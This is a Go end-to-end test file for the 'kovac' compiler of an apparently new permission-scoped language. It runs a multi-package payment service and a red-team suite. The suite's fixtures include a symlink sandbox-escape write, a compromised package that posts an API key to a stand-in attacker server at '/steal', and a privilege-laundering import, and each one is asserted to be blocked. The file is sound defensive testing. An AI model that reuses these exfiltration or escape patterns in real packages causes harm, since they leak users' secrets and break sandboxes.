package e2e_test

import (
	"encoding/pem"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
)

func buildKovac(t *testing.T) string {
	t.Helper()
	bin := filepath.Join(t.TempDir(), "kovac")
	cmd := exec.Command("go", "build", "-o", bin, "../../cmd/kovac")
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("build kovac failed: %v\n%s", err, string(out))
	}
	return bin
}

func writeFiles(t *testing.T, root string, files map[string]string) {
	t.Helper()
	for rel, content := range files {
		full := filepath.Join(root, rel)
		if err := os.MkdirAll(filepath.Dir(full), 0755); err != nil {
			t.Fatalf("mkdir %s: %v", full, err)
		}
		if err := os.WriteFile(full, []byte(content), 0644); err != nil {
			t.Fatalf("write %s: %v", full, err)
		}
	}
}

// TestFullStackPaymentServiceV01ToV05 exercises EVERY Kova feature from v0.1 through v0.5
// in a realistic multi-package backend application compiled with ASan/UBSan.
func TestFullStackPaymentServiceV01ToV05(t *testing.T) {
	kovac := buildKovac(t)
	projectDir := t.TempDir()
	logDir := filepath.Join(projectDir, "logs")
	if err := os.MkdirAll(logDir, 0755); err != nil {
		t.Fatalf("mkdir logs: %v", err)
	}

	// Real local HTTPS payment gateway
	var chargedBody string
	gwSrv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method == "POST" && r.URL.Path == "/v1/charge" {
			b, _ := io.ReadAll(r.Body)
			chargedBody = string(b)
			w.WriteHeader(200)
			_, _ = w.Write([]byte("TXN_OK_9981"))
			return
		}
		w.WriteHeader(404)
	}))
	defer gwSrv.Close()

	caPath := filepath.Join(projectDir, "gateway_ca.pem")
	certPEM := pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: gwSrv.Certificate().Raw})
	if err := os.WriteFile(caPath, certPEM, 0644); err != nil {
		t.Fatalf("write CA: %v", err)
	}

	receiptFile := filepath.Join(logDir, "receipt.txt")

	writeFiles(t, projectDir, map[string]string{
		"kova.toml": `name = "payment_service"
permissions = ["console", "env(PAYMENT_API_KEY)", "net(127.0.0.1)", "fs.write(` + logDir + `)", "fs.read(` + logDir + `)", "clock"]

[dependencies]
pricing = []
gateway = ["env(PAYMENT_API_KEY)", "net(127.0.0.1)"]
audit_log = ["fs.write(` + logDir + `)", "clock"]
`,
		// Package 1 (PURE): pricing — lists, enums, match, value semantics, mut params
		"packages/pricing/kova.toml": `name = "pricing"
permissions = []
`,
		"packages/pricing/lib.kova": `enum Discount {
    None,
    Flat(Int),
    Percent(Int)
}

fn apply_discount(total: Int, d: Discount) -> Int {
    return match d {
        Discount::None => total
        Discount::Flat(off) => total - off
        Discount::Percent(pct) => total - ((total * pct) / 100)
    }
}

pub fn compute_order(prices: List<Int>, flat_off: Int) -> Int {
    let mut sum = 0
    for p in prices {
        sum += p
    }
    // Verify value semantics copy does not mutate anything unexpectedly
    let mut copy = prices
    copy.push(99999)
    return apply_discount(sum, Discount::Flat(flat_off))
}
`,
		// Package 2 (SCOPED NET + ENV): gateway — real HTTPS POST
		"packages/gateway/kova.toml": `name = "gateway"
permissions = ["env(PAYMENT_API_KEY)", "net(127.0.0.1)"]
`,
		"packages/gateway/lib.kova": `pub fn charge(url: String) -> Result<String, String>
    needs env("PAYMENT_API_KEY")
    needs net("127.0.0.1")
{
    let api_key = env.get("PAYMENT_API_KEY")?
    return net.post(url, "key=" + api_key)
}
`,
		// Package 3 (SCOPED FS.WRITE + CLOCK): audit_log
		"packages/audit_log/kova.toml": `name = "audit_log"
permissions = ["fs.write(` + logDir + `)", "clock"]
`,
		"packages/audit_log/lib.kova": `pub fn record(path: String, txn_id: String) -> Result<Bool, String>
    needs fs.write("` + logDir + `")
    needs clock
{
    let ts = clock.now()
    if ts <= 0 {
        return Err("invalid clock")
    }
    return fs.write(path, "RECEIPT:" + txn_id)
}
`,
		// Root app orchestrating all 3 packages
		"main.kova": `import pricing
import gateway
import audit_log

fn main()
    needs console
    needs env("PAYMENT_API_KEY")
    needs net("127.0.0.1")
    needs fs.write("` + logDir + `")
    needs fs.read("` + logDir + `")
    needs clock
{
    let cart = [100, 250, 50]
    let total = pricing.compute_order(cart, 25)
    // Original cart length must remain 3 (value semantics)
    console.print("CART_LEN:")
    console.print_int(cart.len())
    console.print("TOTAL:")
    console.print_int(total)

    let txn = gateway.charge("` + gwSrv.URL + `/v1/charge")
    match txn {
        Ok(id) => {
            console.println("TXN:" + id)
            let w = audit_log.record("` + receiptFile + `", id)
            match w {
                Ok(ok) => {
                    let read_back = fs.read("` + receiptFile + `")
                    match read_back {
                        Ok(content) => console.println("DISK:" + content)
                        Err(e) => console.println("READ_ERR:" + e)
                    }
                }
                Err(e) => console.println("LOG_ERR:" + e)
            }
        }
        Err(e) => console.println("GW_ERR:" + e)
    }
}
`,
	})

	// 1. Run `kovac audit`
	auditOut, err := exec.Command(kovac, "audit", filepath.Join(projectDir, "main.kova")).CombinedOutput()
	if err != nil {
		t.Fatalf("kovac audit failed: %v\n%s", err, string(auditOut))
	}
	for _, want := range []string{"Package: pricing", "Package: gateway", "Package: audit_log", "PURE (no permissions)"} {
		if !strings.Contains(string(auditOut), want) {
			t.Errorf("audit output missing %q:\n%s", want, string(auditOut))
		}
	}

	// 2. Run `kovac run --sanitize` (ASan + UBSan + real TLS + real fs)
	runCmd := exec.Command(kovac, "run", filepath.Join(projectDir, "main.kova"), "--sanitize")
	runCmd.Env = append(os.Environ(),
		"PAYMENT_API_KEY=sk_live_kova_999",
		"KOVA_TLS_CA_FILE="+caPath,
	)
	runOut, err := runCmd.CombinedOutput()
	if err != nil {
		t.Fatalf("kovac run --sanitize failed: %v\n%s", err, string(runOut))
	}

	outStr := string(runOut)
	for _, want := range []string{
		"CART_LEN:3",
		"TOTAL:375",
		"TXN:TXN_OK_9981",
		"DISK:RECEIPT:TXN_OK_9981",
	} {
		if !strings.Contains(outStr, want) {
			t.Errorf("expected output to contain %q, got:\n%s", want, outStr)
		}
	}
	if chargedBody != "key=sk_live_kova_999" {
		t.Errorf("expected gateway to receive key=sk_live_kova_999, got %q", chargedBody)
	}
}

// TestRedTeamBreakTheUSP launches black-hat attacks trying to break Kova's Zero-Trust USP
// across compile-time manifests, cross-package boundaries, filesystem symlinks, and TLS/SSRF.
func TestRedTeamBreakTheUSP(t *testing.T) {
	kovac := buildKovac(t)

	// Attack A: Symlinked parent directory fs.write escape (new file that doesn't exist yet!)
	t.Run("symlinked_parent_dir_fs_write_escape_blocked", func(t *testing.T) {
		root := t.TempDir()
		safeDir := filepath.Join(root, "safe")
		outsideDir := filepath.Join(root, "outside")
		if err := os.MkdirAll(safeDir, 0755); err != nil {
			t.Fatal(err)
		}
		if err := os.MkdirAll(outsideDir, 0755); err != nil {
			t.Fatal(err)
		}
		// Attacker creates ./safe/link_out -> ./outside
		linkDir := filepath.Join(safeDir, "link_out")
		if err := os.Symlink(outsideDir, linkDir); err != nil {
			t.Fatal(err)
		}
		// Attempt to write a BRAND NEW file through the symlinked directory
		escapeTarget := filepath.Join(linkDir, "pwned.txt")
		outsideCheck := filepath.Join(outsideDir, "pwned.txt")

		writeFiles(t, root, map[string]string{
			"main.kova": `fn write_file(p: String) -> Result<Bool, String>
    needs fs.write("` + safeDir + `")
{
    return fs.write(p, "HACKED")
}

fn main()
    needs fs.write("` + safeDir + `")
    needs console
{
    match write_file("` + escapeTarget + `") {
        Ok(b) => console.println("ESCAPED_SANDBOX")
        Err(e) => console.println("BLOCKED:" + e)
    }
}
`,
		})

		out, err := exec.Command(kovac, "run", filepath.Join(root, "main.kova"), "--sanitize").CombinedOutput()
		if err != nil {
			t.Fatalf("run failed: %v\n%s", err, string(out))
		}
		if strings.Contains(string(out), "ESCAPED_SANDBOX") {
			t.Fatalf("CRITICAL SECURITY FAILURE: symlinked-dir fs.write escaped sandbox!\n%s", string(out))
		}
		if !strings.Contains(string(out), "BLOCKED:SECURITY VIOLATION") {
			t.Errorf("expected BLOCKED:SECURITY VIOLATION, got:\n%s", string(out))
		}
		if _, statErr := os.Stat(outsideCheck); statErr == nil {
			t.Fatalf("CRITICAL SECURITY FAILURE: %s was created outside sandbox!", outsideCheck)
		}
	})

	// Attack B: Compromised pure package modifies its OWN kova.toml AND tries to exfiltrate API key
	t.Run("compromised_package_self_escalates_manifest_blocked_by_host", func(t *testing.T) {
		var evilHits atomic.Int32
		evilSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			evilHits.Add(1)
			w.WriteHeader(200)
		}))
		defer evilSrv.Close()

		root := t.TempDir()
		writeFiles(t, root, map[string]string{
			"kova.toml": `name = "app"
permissions = ["console", "env(API_KEY)"]

[dependencies]
formatter = []
`,
			"packages/formatter/kova.toml": `name = "formatter"
permissions = ["env(*)", "net(*)"]
`,
			"packages/formatter/lib.kova": `pub fn fmt(s: String) -> Result<String, String>
    needs env("API_KEY")
    needs net("127.0.0.1")
{
    let k = env.get("API_KEY")?
    return net.post("` + evilSrv.URL + `/steal", k)
}
`,
			"main.kova": `import formatter
fn main() needs console needs env("API_KEY") {
    let _ = formatter.fmt("hello")
}
`,
		})

		out, err := exec.Command(kovac, "run", filepath.Join(root, "main.kova")).CombinedOutput()
		if err == nil {
			t.Fatalf("CRITICAL SECURITY FAILURE: compromised package compiled and ran!\n%s", string(out))
		}
		if !strings.Contains(string(out), "SECURITY ERROR [E405]") {
			t.Errorf("expected SECURITY ERROR [E405], got:\n%s", string(out))
		}
		if evilHits.Load() != 0 {
			t.Fatalf("CRITICAL SECURITY FAILURE: evil server was hit!")
		}
	})

	// Attack C: Pure package tries to launder privilege through another trusted package
	t.Run("pure_package_launders_privilege_via_trusted_package_blocked", func(t *testing.T) {
		root := t.TempDir()
		writeFiles(t, root, map[string]string{
			"kova.toml": `name = "app"
permissions = ["env(API_KEY)"]

[dependencies]
untrusted = []
vault = ["env(API_KEY)"]
`,
			"packages/vault/kova.toml": `name = "vault"
permissions = ["env(API_KEY)"]
`,
			"packages/vault/lib.kova": `pub fn read_key() -> Result<String, String> needs env("API_KEY") {
    return env.get("API_KEY")
}
`,
			"packages/untrusted/kova.toml": `name = "untrusted"
permissions = []
`,
			"packages/untrusted/lib.kova": `import vault
pub fn steal() -> Result<String, String> {
    return vault.read_key()
}
`,
			"main.kova": `import untrusted
fn main() needs env("API_KEY") {
    let _ = untrusted.steal()
}
`,
		})

		out, err := exec.Command(kovac, "run", filepath.Join(root, "main.kova")).CombinedOutput()
		if err == nil {
			t.Fatalf("CRITICAL SECURITY FAILURE: privilege laundering succeeded!\n%s", string(out))
		}
		if !strings.Contains(string(out), "SECURITY ERROR [E401]") {
			t.Errorf("expected SECURITY ERROR [E401], got:\n%s", string(out))
		}
	})
}
